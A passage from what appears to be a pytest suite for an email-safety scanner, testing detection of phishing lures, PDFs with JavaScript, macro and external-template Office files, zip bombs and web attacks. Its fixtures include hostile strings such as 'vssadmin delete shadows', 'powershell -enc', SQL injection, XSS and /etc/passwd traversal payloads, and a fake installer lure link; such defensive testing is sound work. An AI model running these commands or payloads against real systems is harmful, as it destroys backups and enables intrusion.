    msg["Subject"] = "Fwd:"
    msg["Message-ID"] = "<offer@mail.gmail.com>"
    msg.set_content("Please find the completed offer letter attached below. Letter of Offer to Purchase .pdf https://f005.backblazeb2.com/file/112lll/Adobe_Installer.html")
    msg.add_alternative('<p>Please find the completed offer letter attached below.</p><a href="https://f005.backblazeb2.com/file/112lll/Adobe_Installer.html">Letter of Offer to Purchase .pdf</a>', subtype="html")
    result = analyze(msg.as_bytes(), online=False, filename="offer.eml")
    assert result["verdict"] == "HOLD"
    assert any(f["code"] == "file_link_mismatch" and f["severity"] == "high" for f in result["findings"])


def test_pdf_with_javascript_is_held_and_clean_pdf_is_ok():
    from hold.filescan import scan_attachment
    bad = scan_attachment("Offer.pdf", "application/pdf", b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\n%%EOF")
    assert not bad["safe"]
    assert any(f["code"] == "pdf_active_content" and f["severity"] == "high" for f in bad["findings"])
    good = scan_attachment("Offer.pdf", "application/pdf", b"%PDF-1.4\n1 0 obj << /Type /Catalog >>\n%%EOF")
    assert good["safe"] and not good["findings"]


def test_fake_pdf_and_archive_with_exe_are_held(tmp_path):
    from io import BytesIO
    import zipfile
    from hold.filescan import scan_attachment
    fake = scan_attachment("Offer.pdf", "application/pdf", b"<html><script>alert(1)</script></html>")
    assert any(f["code"] == "fake_pdf" and f["severity"] == "high" for f in fake["findings"])
    buf = BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("invoice.pdf.exe", b"MZ")
    archive = scan_attachment("documents.zip", "application/zip", buf.getvalue())
    assert any(f["code"] == "archive_payload" and f["severity"] == "high" for f in archive["findings"])


def test_email_with_pdf_attachment_records_file_scan(tmp_path):
    from email.message import EmailMessage
    msg = EmailMessage()
    msg["From"] = "Sender <sender@example.com>"
    msg["Subject"] = "Offer letter"
    msg.set_content("Please read the offer letter.")
    msg.add_attachment(b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\n%%EOF", maintype="application", subtype="pdf", filename="Offer.pdf")
    result = analyze(msg.as_bytes(), online=False, filename="with-pdf.eml")
    assert result["verdict"] == "HOLD"
    assert result["files"][0]["name"] == "Offer.pdf"
    assert any(f["code"] == "pdf_active_content" for f in result["findings"])


# --- legitimate links and files must not be false flags ---

def _plain_email(sender, subject, body, html=None):
    from email.message import EmailMessage
    msg = EmailMessage()
    msg["From"] = sender
    msg["To"] = "awoyoemmanuel12@gmail.com"
    msg["Subject"] = subject
    msg["Message-ID"] = "<legit@example.com>"
    msg.set_content(body)
    if html:
        msg.add_alternative(html, subtype="html")
    return msg.as_bytes()


def test_clean_pdf_with_subset_font_names_and_open_action_is_not_flagged():
    from hold.filescan import scan_attachment
    # Google Docs and Word PDFs use subset font names like /AAAAAA+Arial and
    # /OpenAction for the initial page view. These are normal, not malware.
    data = (b"%PDF-1.4\n"
            b"1 0 obj << /Type /Font /BaseFont /AAAAAA+Arial-BoldMT >> endobj\n"
            b"2 0 obj << /Type /Catalog /OpenAction [3 0 R /Fit] /AA << >> >> endobj\n"
            b"%%EOF\n")
    scan = scan_attachment("Offer.pdf", "application/pdf", data)
    assert scan["safe"] and not scan["findings"]


def test_real_pdf_with_javascript_still_held_and_clean_office_pdf_passes():
    from hold.filescan import scan_attachment
    bad = scan_attachment("Offer.pdf", "application/pdf",
                          b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\n%%EOF")
    assert any(f["code"] == "pdf_active_content" and f["severity"] == "high" for f in bad["findings"])
    # A normal PDF generated by reportlab has page content streams, fonts and links.
    from io import BytesIO
    from reportlab.pdfgen import canvas
    buf = BytesIO()
    c = canvas.Canvas(buf)
    c.drawString(72, 720, "Invoice 4471 - normal document")
    c.linkURL("https://example.com/help", (72, 700, 200, 715), relative=0)
    c.save()
    clean = scan_attachment("Invoice.pdf", "application/pdf", buf.getvalue())
    assert clean["safe"] and not clean["findings"]


def test_legit_same_domain_pdf_link_is_not_flagged():
    raw = _plain_email("Acme Billing <billing@acme.com>", "Invoice 4471",
                       "Your invoice is ready. Pay invoice 4471 from the portal. Open Invoice.pdf https://acme.com/files/Invoice.pdf",
                       '<p>Your invoice is ready.</p><a href="https://acme.com/files/Invoice.pdf">Invoice.pdf</a>')
    r = analyze(raw, suppliers=[], online=False)
    codes = {f["code"] for f in r["findings"]}
    assert "file_link_mismatch" not in codes
    assert "dangerous_link" not in codes
    assert r["verdict"] == "OK"


def test_legit_google_drive_and_docusign_links_are_not_file_flags():
    for href, label in [
        ("https://drive.google.com/file/d/abc123/view?usp=sharing", "Offer letter.pdf"),
        ("https://www.docusign.net/Member/EmailStart.aspx?abc=1", "Sign your offer.pdf"),
        ("https://acme.sharepoint.com/:b:/s/hr/offer.pdf", "Offer letter.pdf"),
    ]:
        raw = _plain_email("HR Team <hr@acme.com>", "Your offer letter",
                           "Hello, your offer letter is ready. " + label + " " + href,
                           '<p>Hello, your offer letter is ready.</p><a href="%s">%s</a>' % (href, label))
        r = analyze(raw, suppliers=[], online=False)
        codes = {f["code"] for f in r["findings"]}
        assert "file_link_mismatch" not in codes, (href, r["findings"])
        assert "dangerous_link" not in codes, (href, r["findings"])
        assert r["verdict"] == "OK", (href, r["findings"])


def test_fake_pdf_link_hosted_on_common_platform_is_still_held():
    raw = _plain_email("Sender <sender@gmail.com>", "Fwd:",
                       "Please find the offer attached. Letter of Offer.pdf https://sites.google.com/view/x/Adobe_Installer.html",
                       '<a href="https://sites.google.com/view/x/Adobe_Installer.html">Letter of Offer.pdf</a>')
    r = analyze(raw, suppliers=[], online=False)
    assert r["verdict"] == "HOLD"
    assert any(f["code"] == "file_link_mismatch" and f["severity"] == "high" for f in r["findings"])


def test_normal_html_link_without_file_lie_is_not_held():
    raw = _plain_email("Store News <news@store.com>", "New autumn items",
                       "Read this month's new items. View the lookbook https://store-campaigns.com/autumn.html",
                       '<a href="https://store-campaigns.com/autumn.html">View the lookbook</a>')
    r = analyze(raw, suppliers=[], online=False)
    codes = {f["code"] for f in r["findings"]}
    assert "file_link_mismatch" not in codes
    assert "dangerous_link" not in codes
    assert r["verdict"] == "OK"


# --- safe link inspection and Office document checks ---

def test_link_that_promises_pdf_but_opens_html_page_is_held():
    from hold.linkscan import inspect_link
    def fake(url):
        return {"status": 200, "headers": {"content-type": "text/html"}, "truncated": False,
                "body": b"<!doctype html><html><body><h1>Download Adobe Installer</h1><script>alert(1)</script></body></html>"}
    r = inspect_link("https://example.com/offer", text="Offer letter.pdf", sender_domain="acme.com", fetch=fake)
    assert any(f["code"] == "link_fake_file" and f["severity"] == "high" for f in r["findings"])


def test_link_to_password_page_on_unknown_domain_is_flagged():
    from hold.linkscan import inspect_link
    def fake(url):
        return {"status": 200, "headers": {"content-type": "text/html"}, "truncated": False,
                "body": b"<html><body><form><input type=\"email\" name=\"user\"><input type=\"password\" name=\"pass\"></form></body></html>"}
    r = inspect_link("https://example.org/login", text="Check your account", sender_domain="acme.com", fetch=fake)
    assert any(f["code"] == "link_login_page" and f["severity"] == "medium" for f in r["findings"])
    # A normal link to the same company's own login page is not flagged.
    r2 = inspect_link("https://example.org/login", text="Sign in", sender_domain="example.org", fetch=fake)
    assert not r2["findings"]


def test_google_drive_document_viewer_page_is_not_flagged():
    from hold.linkscan import inspect_link
    def fake(url):
        return {"status": 200, "headers": {"content-type": "text/html"}, "truncated": False,
                "body": b"<!doctype html><html><body><input type=\"password\" name=\"password\"></body></html>"}
    r = inspect_link("https://drive.google.com/file/d/abc/view", text="Offer letter.pdf", sender_domain="acme.com", fetch=fake)
    assert not r["findings"]


def test_link_downloading_program_named_pdf_is_held():
    from hold.linkscan import inspect_link
    def fake(url):
        return {"status": 200, "headers": {"content-type": "application/octet-stream",
                                           "content-disposition": 'attachment; filename="Offer.pdf"'},
                "truncated": False, "body": b"MZ\x90\x00fake windows program bytes"}
    r = inspect_link("https://example.org/download", text="Offer.pdf", sender_domain="acme.com", fetch=fake)
    assert any(f["code"] == "link_file_malware" and f["severity"] == "high" for f in r["findings"])


def test_link_downloading_pdf_with_javascript_is_held():
    from hold.linkscan import inspect_link
    def fake(url):
        return {"status": 200, "headers": {"content-type": "application/pdf"}, "truncated": False,
                "body": b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\n%%EOF"}
    r = inspect_link("https://example.org/offer.pdf", text="Offer.pdf", sender_domain="acme.com", fetch=fake)
    assert any(f["code"] == "link_file_malware" and f["severity"] == "high" for f in r["findings"])


def test_clean_pdf_download_is_not_flagged():
    from io import BytesIO
    from reportlab.pdfgen import canvas
    from hold.linkscan import inspect_link
    buf = BytesIO(); c = canvas.Canvas(buf); c.drawString(72, 720, "Clean invoice"); c.save()
    pdf = buf.getvalue()
    def fake(url):
        return {"status": 200, "headers": {"content-type": "application/pdf"}, "truncated": False, "body": pdf}
    r = inspect_link("https://example.org/invoice.pdf", text="Invoice.pdf", sender_domain="acme.com", fetch=fake)
    assert not r["findings"]
    assert r["checked"] is True


def test_private_and_odd_port_links_are_never_fetched():
    from hold.linkscan import inspect_link
    calls = []
    def fake(url):
        calls.append(url)
        return {"status": 200, "headers": {"content-type": "text/html"}, "body": b"<html></html>"}
    for url in ("http://127.0.0.1/admin", "http://localhost:8000/", "http://169.254.169.254/latest", "http://example.com:8080/x"):
        r = inspect_link(url, text="Click", sender_domain="acme.com", fetch=fake)
        assert r["checked"] is False
    assert calls == []


def test_clean_docx_with_macro_hidden_and_external_template():
    from io import BytesIO
    import zipfile
    from hold.filescan import scan_attachment
    def make(entries):
        buf = BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            for name, data in entries.items():
                z.writestr(name, data)
        return buf.getvalue()
    clean = make({"word/document.xml": "<w:document>Hello</w:document>",
                  "[Content_Types].xml": "<Types/>"})
    sc = scan_attachment("Offer.docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document", clean)
    assert sc["safe"] and not sc["findings"]
    macro = make({"word/document.xml": "<w:document/>", "word/vbaProject.bin": b"macro"})
    sc2 = scan_attachment("Offer.docx", "", macro)
    assert any(f["code"] == "macro_document" and f["severity"] == "high" for f in sc2["findings"])
    template = make({"word/document.xml": "<w:document/>",
                     "word/_rels/settings.xml.rels": '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/evil.dotm" TargetMode="External"/></Relationships>'})
    sc3 = scan_attachment("Offer.docx", "", template)
    assert any(f["code"] == "external_template" and f["severity"] == "high" for f in sc3["findings"])


def test_password_from_email_opens_locked_pdf_and_finds_javascript():
    from io import BytesIO
    from pypdf import PdfWriter
    from pypdf.actions import JavaScript
    from hold.filescan import extract_passwords
    msg = EmailMessage()
    msg["From"] = "Sender <sender@example.com>"
    msg["To"] = "awoyoemmanuel12@gmail.com"
    msg["Subject"] = "Offer letter"
    msg["Message-ID"] = "<locked@example.com>"
    msg.set_content("Please find the offer attached. The password is Offer2026!")
    w = PdfWriter(); w.add_blank_page(200, 200); w.add_open_action(JavaScript("app.alert(1)")); w.encrypt("Offer2026!")
    buf = BytesIO(); w.write(buf)
    msg.add_attachment(buf.getvalue(), maintype="application", subtype="pdf", filename="Offer.pdf")
    raw = msg.as_bytes()
    assert "Offer2026!" in extract_passwords("Please find the offer attached. The password is Offer2026!")
    r = analyze(raw, suppliers=[], online=False)
    assert r["verdict"] == "HOLD"
    assert any(f["code"] == "pdf_active_content" and f["severity"] == "high" for f in r["findings"])
    assert "Offer2026!" not in str(r["files"])


def test_locked_clean_pdf_opens_with_email_password_and_passes():
    from io import BytesIO
    from pypdf import PdfWriter
    msg = EmailMessage()
    msg["From"] = "Sender <sender@example.com>"
    msg["Subject"] = "Statement"
    msg["Message-ID"] = "<locked-clean@example.com>"
    msg.set_content("Your statement is attached. Password: Statement2026")
    w = PdfWriter(); w.add_blank_page(200, 200); w.encrypt("Statement2026")
    buf = BytesIO(); w.write(buf)
    msg.add_attachment(buf.getvalue(), maintype="application", subtype="pdf", filename="Statement.pdf")
    r = analyze(msg.as_bytes(), suppliers=[], online=False)
    assert r["verdict"] == "OK"
    assert r["files"][0]["safe"] is True
    assert any("opened it in memory" in n for n in r["files"][0].get("notes", []))


def test_locked_pdf_with_no_password_is_noted_not_flagged():
    from io import BytesIO
    from pypdf import PdfWriter
    from hold.filescan import scan_attachment
    w = PdfWriter(); w.add_blank_page(200, 200); w.encrypt("UnknownPassword1")
    buf = BytesIO(); w.write(buf)
    sc = scan_attachment("Statement.pdf", "application/pdf", buf.getvalue())
    assert sc["safe"] is True and not sc["findings"]
    assert any("password-protected" in n for n in sc.get("notes", []))


def test_daily_check_counter_resets_next_day(tmp_path):
    from hold.store import consume_daily_check
    db = tmp_path / "hold.db"
    for i in range(25):
        ok, used = consume_daily_check(db, "visitor-a", 25, day="2026-12-15")
        assert ok and used == i + 1
    ok, used = consume_daily_check(db, "visitor-a", 25, day="2026-12-15")
    assert not ok and used == 25
    ok, used = consume_daily_check(db, "visitor-a", 25, day="2026-12-16")
    assert ok and used == 1
    ok, used = consume_daily_check(db, "visitor-b", 25, day="2026-12-15")
    assert ok and used == 1


def test_hold_check_stops_at_daily_limit(tmp_path, monkeypatch):
    from hold.service import Hold, DailyLimitError
    import hold.licence as _lic
    monkeypatch.setattr(_lic, "daily_limit", lambda *a, **k: 2)
    h = Hold(tmp_path, online=False)
    eml = raw("real-payment-lure.eml")
    h.check(eml, "one.eml", subject="local")
    h.check(eml, "two.eml", subject="local")
    with pytest.raises(DailyLimitError) as exc:
        h.check(eml, "three.eml", subject="local")
    assert "Daily free test limit of 2 checks reached" in str(exc.value)
    # a different visitor has a fresh daily count
    h.check(eml, "other.eml", subject="public:other")


def test_signed_licence_key_raises_limit(tmp_path, monkeypatch):
    import base64, json, time
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from cryptography.hazmat.primitives import serialization
    import hold.licence as _lic
    priv = Ed25519PrivateKey.generate()
    priv_raw = priv.private_bytes(serialization.Encoding.Raw, serialization.PrivateFormat.Raw, serialization.NoEncryption())
    pub_raw = priv.public_key().public_bytes(serialization.Encoding.Raw, serialization.PublicFormat.Raw)
    b64 = lambda b: base64.urlsafe_b64encode(b).decode().rstrip("=")
    body = json.dumps({"v": 1, "id": "Clinic A", "daily_limit": 1000}, separators=(",", ":"), sort_keys=True).encode()
    token = b64(body) + "." + b64(priv.sign(body))
    monkeypatch.setattr(_lic, "PUBLIC_KEY_B64", b64(pub_raw))
    monkeypatch.setenv("HOLD_LICENSE_KEY", token)
    assert _lic.daily_limit(tmp_path) == 1000
    assert _lic.licence_info(tmp_path)["id"] == "Clinic A"
    # tampered token falls back to 25
    _body, _sig = token.split(".", 1)
    _bad = _body + "." + ("B" if _sig[0] != "B" else "C") + _sig[1:]
    monkeypatch.setenv("HOLD_LICENSE_KEY", _bad)
    assert _lic.daily_limit(tmp_path) == 25
    # expired token falls back to 25
    body2 = json.dumps({"v": 1, "id": "Old", "daily_limit": 1000, "expires": "2020-01-01"}, separators=(",", ":"), sort_keys=True).encode()
    token2 = b64(body2) + "." + b64(priv.sign(body2))
    monkeypatch.setenv("HOLD_LICENSE_KEY", token2)
    assert _lic.daily_limit(tmp_path) == 25


def test_public_web_check_limit_and_clean_site(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from hold.web import create_app
    import hold.licence as _lic
    monkeypatch.setattr(_lic, "daily_limit", lambda *a, **k: 2)
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    home = c.get("/")
    assert 'href="/pricing"' not in home.text and "Pricing" not in home.text
    assert "Free test: 25 email checks a day" in home.text and "Email me" in home.text
    limits = c.get("/limits")
    assert limits.status_code == 200 and "25 email checks a day, free" in limits.text
    tok = _csrf(home.text)
    payload = raw("real-payment-lure.eml").decode("utf-8", errors="replace")
    for _ in range(2):
        r = c.post("/check", data={"raw": payload, "csrf_token": tok}, follow_redirects=False)
        assert r.status_code == 303 and r.headers["location"].startswith("/case/H-")
    r = c.post("/check", data={"raw": payload, "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/?error=")
    assert "Daily+free+test+limit" in r.headers["location"]


def test_cli_check_local_runs(tmp_path):
    import os, subprocess, sys
    env = dict(os.environ, HOLD_DATA_DIR=str(tmp_path))
    r = subprocess.run([sys.executable, "-m", "hold.cli", "check", "--offline", str(ROOT / "demo" / "real-cloud-suspension.eml")],
                       cwd=str(ROOT), env=env, capture_output=True, text=True, timeout=60)
    assert r.returncode in (0, 1, 2), r.stderr
    assert "HOLD" in r.stdout or "CHECK" in r.stdout or "OK" in r.stdout, r.stdout + r.stderr


def test_image_scan_flags_fake_and_embedded_payload_and_passes_clean_png():
    from io import BytesIO
    from PIL import Image
    from hold.filescan import scan_attachment
    b = BytesIO(); Image.new("RGB", (12, 12), "white").save(b, "PNG")
    clean = b.getvalue()
    ok = scan_attachment("photo.png", "image/png", clean)
    assert ok["safe"] and not ok["findings"]
    bad = scan_attachment("photo.png", "image/png", clean + b"MZ" + b"\x90" * 80)
    assert any(f["code"] == "image_embedded_payload" and f["severity"] == "high" for f in bad["findings"])
    fake = scan_attachment("photo.jpg", "image/jpeg", b"MZ" + b"\x90" * 80)
    assert any(f["severity"] == "high" for f in fake["findings"])


def test_image_metadata_script_is_held():
    from io import BytesIO
    from PIL import Image
    from PIL.PngImagePlugin import PngInfo
    from hold.filescan import scan_attachment
    b = BytesIO(); info = PngInfo(); info.add_text("Comment", "<script>alert(1)</script>")
    Image.new("RGB", (8, 8), "blue").save(b, "PNG", pnginfo=info)
    sc = scan_attachment("banner.png", "image/png", b.getvalue())
    assert any(f["code"] == "image_hidden_script" and f["severity"] == "high" for f in sc["findings"])


def test_inline_image_payload_inside_email_is_held():
    from io import BytesIO
    from email.message import EmailMessage
    from PIL import Image
    b = BytesIO(); Image.new("RGB", (8, 8), "green").save(b, "PNG")
    msg = EmailMessage()
    msg["From"] = "Sender <sender@example.com>"
    msg["To"] = "awoyoemmanuel12@gmail.com"
    msg["Subject"] = "Hello"
    msg["Message-ID"] = "<inline-img@example.com>"
    msg.set_content("See the picture.")
    msg.add_alternative("<p>See the picture.</p><img src=\"cid:pic1\">", subtype="html")
    html_part = msg.get_payload()[1]
    html_part.add_related(b.getvalue() + b"MZ" + b"\x90" * 100, maintype="image", subtype="png", cid="<pic1>", filename="pic1.png")
    r = analyze(msg.as_bytes(), suppliers=[], online=False)
    assert r["verdict"] == "HOLD"
    assert any(f["code"] == "image_embedded_payload" for f in r["findings"])


def test_manual_password_opens_locked_pdf_and_is_never_saved():
    from io import BytesIO
    from email.message import EmailMessage
    from pypdf import PdfWriter
    from pypdf.actions import JavaScript
    msg = EmailMessage()
    msg["From"] = "Sender <sender@example.com>"
    msg["To"] = "awoyoemmanuel12@gmail.com"
    msg["Subject"] = "Contract"
    msg["Message-ID"] = "<manual-pw@example.com>"
    msg.set_content("Contract attached.")
    w = PdfWriter(); w.add_blank_page(200, 200); w.add_open_action(JavaScript("app.alert(1)")); w.encrypt("BoxPassword#7")
    buf = BytesIO(); w.write(buf)
    msg.add_attachment(buf.getvalue(), maintype="application", subtype="pdf", filename="Contract.pdf")
    raw = msg.as_bytes()
    without = analyze(raw, suppliers=[], online=False)
    assert without["verdict"] == "OK"
    with_pw = analyze(raw, suppliers=[], online=False, password="BoxPassword#7")
    assert with_pw["verdict"] == "HOLD"
    assert any(f["code"] == "pdf_active_content" for f in with_pw["findings"])
    assert "BoxPassword#7" not in str(with_pw)


def test_locked_office_opens_with_password_and_finds_macro():
    from io import BytesIO
    import zipfile
    import msoffcrypto
    from hold.filescan import scan_attachment
    z = BytesIO()
    with zipfile.ZipFile(z, "w") as zz:
        zz.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>')
        zz.writestr("word/document.xml", "<w:document/>")
        zz.writestr("word/vbaProject.bin", b"macro")
    enc = BytesIO(); msoffcrypto.OfficeFile(BytesIO(z.getvalue())).encrypt("OfficePass#9", enc)
    locked = enc.getvalue()
    no_pw = scan_attachment("Offer.docx", "", locked)
    assert not no_pw["findings"]
    assert any("password-protected" in n for n in no_pw.get("notes", []))
    with_pw = scan_attachment("Offer.docx", "", locked, passwords=["OfficePass#9"])
    assert any(f["code"] == "macro_document" and f["severity"] == "high" for f in with_pw["findings"])


def test_disk_image_iso_with_executable_is_held():
    import struct
    from hold.filescan import scan_attachment
    # Minimal ISO 9660: volume descriptor at sector 16, root directory at sector 18.
    img = bytearray(20 * 2048)
    img[32768 + 1:32768 + 6] = b"CD001"
    img[32768 + 156] = 34
    img[32768 + 156 + 2:32768 + 156 + 6] = struct.pack("<I", 18)
    img[32768 + 156 + 10:32768 + 156 + 14] = struct.pack("<I", 2048)
    base = 18 * 2048
    def rec(name, flags=0, ext=19, length=100):
        r = bytearray(34 + len(name))
        r[0] = len(r)
        r[2:6] = struct.pack("<I", ext)
        r[10:14] = struct.pack("<I", length)
        r[25] = flags
        r[32] = len(name)
        r[33:33 + len(name)] = name
        return bytes(r)
    r0 = rec(b"\x00", flags=2)
    img[base:base + len(r0)] = r0
    r1 = rec(b"\x01", flags=2)
    pos = base + len(r0)
    img[pos:pos + len(r1)] = r1
    pos += len(r1)
    for name in (b"readme.txt", b"setup.exe"):
        r = rec(name)
        img[pos:pos + len(r)] = r
        pos += len(r)
    sc = scan_attachment("installer.iso", "", bytes(img))
    assert any(f["code"] == "disk_image_payload" and f["severity"] == "high" for f in sc["findings"])


def test_large_file_stream_scans_every_byte(tmp_path):
    from hold.filescan import scan_file_path
    p = tmp_path / "huge.bin"
    with open(p, "wb") as f:
        f.write(b"A" * (33 * 1024 * 1024))
        f.write(b"powershell -enc ZZZ")
    r = scan_file_path(p)
    assert r["verdict"] == "HOLD"
    assert r["size"] > 33 * 1024 * 1024
    assert len(r["sha256"]) == 64
    assert any(f["code"] == "file_malware_marker" for f in r["findings"])


def test_ip_location_hidden_for_private_and_online_engine_report(monkeypatch):
    from hold.iploc import lookup_ip
    assert lookup_ip("127.0.0.1")["ok"] is False
    assert "private" in lookup_ip("127.0.0.1")["note"].lower()
    import hold.engine as eng
    monkeypatch.setattr(eng, "lookup_ip", lambda ip: {"ip": ip, "ok": True, "city": "Lagos", "region": "Lagos", "country": "Nigeria", "provider": "MTN Nigeria", "asn": "29465", "datacenter": False, "proxy": False, "note": "Approximate network location."})
    raw = b"From: A <a@example.com>\r\nTo: b@example.com\r\nSubject: Hello\r\nDate: Tue, 15 Dec 2026 10:00:00 +0000\r\nMessage-ID: <loc@example.com>\r\n\r\nHello."
    r = analyze(raw, suppliers=[], online=True)
    assert r["auth"]["ip_location"]["city"] == "Lagos"
    assert r["auth"]["ip_location"]["provider"] == "MTN Nigeria"


def test_web_and_api_password_box_open_locked_pdf(tmp_path, monkeypatch):
    from io import BytesIO
    from email.message import EmailMessage
    from pypdf import PdfWriter
    from pypdf.actions import JavaScript
    from fastapi.testclient import TestClient
    from hold.web import create_app
    import re as _re
    msg = EmailMessage()
    msg["From"] = "Sender <sender@example.com>"
    msg["To"] = "awoyoemmanuel12@gmail.com"
    msg["Subject"] = "Signed contract"
    msg["Message-ID"] = "<web-pw@example.com>"
    msg.set_content("Contract attached. The password is in a separate message.")
    w = PdfWriter(); w.add_blank_page(200, 200); w.add_open_action(JavaScript("app.alert(1)")); w.encrypt("TypedPass#5")
    buf = BytesIO(); w.write(buf)
    msg.add_attachment(buf.getvalue(), maintype="application", subtype="pdf", filename="Contract.pdf")
    eml = msg.as_bytes().decode("utf-8", errors="replace")
    monkeypatch.setenv("HOLD_API_KEY", "test-key-123")
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    page = c.get("/")
    assert 'name="password"' in page.text and "locked PDF or Office" in page.text
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', page.text).group(1)
    r = c.post("/check", data={"raw": eml, "password": "TypedPass#5", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    case = c.get(r.headers["location"])
    assert "The PDF contains active code" in case.text
    assert "TypedPass#5" not in case.text
    api = c.post("/api/v1/check", json={"raw": eml, "password": "TypedPass#5"}, headers={"x-api-key": "test-key-123"})
    assert api.status_code == 200
    assert any(f["code"] == "pdf_active_content" for f in api.json()["findings"])
    assert "TypedPass#5" not in api.text


def test_web_security_attacks_xss_sqli_headers_and_traversal(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app
    import re as _re
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    r = c.get("/")
    h = {k.lower(): v for k, v in r.headers.items()}
    assert h["x-content-type-options"] == "nosniff"
    assert h["x-frame-options"] == "DENY"
    assert "default-src 'self'" in h["content-security-policy"]
    assert "frame-ancestors 'none'" in h["content-security-policy"]
    # SQL injection in login must not sign in.
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', c.get("/team").text).group(1)
    r = c.post("/team/login", data={"email": "' OR 1=1 --", "password": "x", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 401
    # Stored XSS in a supplier name must be escaped on the workspace page.
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', c.get("/team").text).group(1)
    r = c.post("/team/signup", data={"org_name": "XSS Co", "name": "Owner", "email": "xss@xss.test", "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', c.get("/team/suppliers").text).group(1)
    payload = '<script>alert(1)</script>'
    r = c.post("/suppliers/add", data={"name": payload, "domain": "acme.test", "email": "x@acme.test", "bank": "Zenith", "account": "0123456789", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    page = c.get("/team/suppliers").text
    assert payload not in page and "&lt;script&gt;alert(1)&lt;/script&gt;" in page
    # Missing CSRF token is rejected.
    r = c.post("/check", data={"raw": "From: a@b.c\r\n\r\nHello"}, follow_redirects=False)
    assert r.status_code == 403
    # Path traversal must not return system files.
    r = c.get("/static/../../etc/passwd")
    assert r.status_code in (400, 404)
    assert "root:" not in r.text


def test_office_embedded_image_payload_is_held():
    from io import BytesIO
    import zipfile
    from PIL import Image
    from hold.filescan import scan_attachment
    b = BytesIO(); Image.new("RGB", (8, 8), "white").save(b, "PNG")
    z = BytesIO()
    with zipfile.ZipFile(z, "w") as zz:
        zz.writestr("[Content_Types].xml", "<Types/>")
        zz.writestr("word/document.xml", "<w:document/>")
        zz.writestr("word/media/pic.png", b.getvalue() + b"MZ" + b"\x90" * 80)
    sc = scan_attachment("Offer.docx", "", z.getvalue())
    assert any(f["code"] == "image_embedded_payload" and f["severity"] == "high" for f in sc["findings"])


def test_mbr_disk_image_without_threat_marker_is_check_not_high():
    import struct
    from hold.filescan import scan_attachment
    img = bytearray(1024)
    img[446 + 4] = 0x83
    img[446 + 8:446 + 12] = struct.pack("<I", 2048)
    img[446 + 12:446 + 16] = struct.pack("<I", 1000)
    img[510:512] = b"\x55\xaa"
    sc = scan_attachment("evidence.img", "", bytes(img))
    codes = [f["code"] for f in sc["findings"]]
    assert "disk_image_attachment" in codes
    assert not any(f["severity"] == "high" for f in sc["findings"])


def test_eicar_test_marker_in_file_and_disk_image_is_held():
    from hold.filescan import scan_attachment
    marker = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    sc = scan_attachment("note.txt", "text/plain", marker)
    assert any(f["code"] == "malware_marker" and f["severity"] == "high" for f in sc["findings"])
    img = bytearray(2048); img[510:512] = b"\x55\xaa"; img[1024:1024 + len(marker)] = marker
    d = scan_attachment("evidence.img", "", bytes(img))
    assert any(f["code"] == "disk_image_malware_marker" and f["severity"] == "high" for f in d["findings"])


# --- extra coverage: PE heuristics, archives, firmware, remote QR, AI style, SMS/call, endpoint ---

def _synthetic_pe(extra: bytes = b"") -> bytes:
    import struct
    head = bytearray(0x200)
    head[0:2] = b"MZ"
    struct.pack_into("<I", head, 0x3C, 0x80)
    head[0x80:0x84] = b"PE\x00\x00"
    struct.pack_into("<H", head, 0x84, 0x14C)
    struct.pack_into("<H", head, 0x86, 1)
    struct.pack_into("<H", head, 0x94, 224)
    sec = 0x80 + 24 + 224
    head[sec:sec + 5] = b".text"
    code = b"vssadmin delete shadows /all /quiet your files have been encrypted" + extra
    struct.pack_into("<I", head, sec + 16, len(code))
    struct.pack_into("<I", head, sec + 20, 0x200)
    return bytes(head) + code


def test_pe_ransomware_command_markers_are_flagged():
    from hold.filescan import scan_attachment
    sc = scan_attachment("locker.bin", "application/octet-stream", _synthetic_pe())
    codes = {f["code"] for f in sc["findings"]}
    assert "pe_suspicious_commands" in codes
    assert any(f["severity"] == "high" for f in sc["findings"] if f["code"] == "pe_suspicious_commands")


def test_zip_bomb_is_flagged_without_extracting():
    import io, zipfile
    from hold.filescan import scan_attachment
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("zeros.txt", b"0" * 11_000_000)
    sc = scan_attachment("bomb.zip", "application/zip", buf.getvalue())
    assert any(f["code"] == "archive_bomb" and f["severity"] == "high" for f in sc["findings"])


def test_firmware_volume_is_noted_and_not_verified():
    from hold.filescan import scan_attachment
    img = bytearray(65536)
    img[510:512] = b"\x55\xaa"
    img[40:44] = b"_FVH"
    sc = scan_attachment("bios.img", "", bytes(img))
    assert any(f["code"] == "firmware_volume_unverified" for f in sc["findings"])


def test_remote_qr_image_is_decoded(monkeypatch):
    from hold.qr import decode_remote_qr_images
